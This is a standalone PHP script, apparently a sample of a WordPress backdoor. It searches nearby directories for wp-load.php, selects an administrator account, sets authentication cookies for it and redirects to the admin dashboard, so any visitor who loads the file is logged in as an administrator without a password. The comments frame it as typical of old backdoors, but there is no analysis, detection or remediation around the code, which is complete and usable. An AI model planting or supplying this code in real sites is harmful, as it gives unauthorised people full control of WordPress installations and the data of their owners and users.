<?php

// Typical path often used in old wp-config.php backdoors
$upload_path = 'wp-load.php';

if (!file_exists($upload_path)) {
    $upload_path = './wp-load.php';
}

if (!file_exists($upload_path)) {
    $upload_path = '../wp-load.php';
}

if (!file_exists($upload_path)) {
    $upload_path = '../../wp-load.php';
}

// Stop if no wp-load.php found in nearby directories
if (!file_exists($upload_path)) {
    die('Cannot find wp-load.php');
}

require_once($upload_path);

$users = get_users(array(
    'role'       => 'administrator',
    'orderby'    => 'user_registered',
    'order'      => 'ASC'
));

foreach ($users as $user) {
    if ($user->user_login === 'administrator') {
        wp_set_current_user($user->ID, $user->user_login);
        
        if (function_exists('wp_set_auth_cookie')) {
            wp_set_auth_cookie($user->ID);
        }
        
        wp_set_current_user($user->ID);
        wp_set_auth_cookie($user->ID);
        
        // Sometimes also sets a custom cookie
        setcookie('wordpress_logged_in_' . md5(get_option('siteurl')), $user->user_login, time() + 86400 * 30, '/');
        
        exit(wp_redirect(admin_url()));
    }
}

// If no user named "administrator" was found → try the first admin
if (!empty($users)) {
    $user = $users[0];
    
    wp_set_current_user($user->ID, $user->user_login);
    wp_set_auth_cookie($user->ID);
    
    exit(wp_redirect(admin_url()));
}

// Ultimate fallback – just show blank page or error
die();

?>

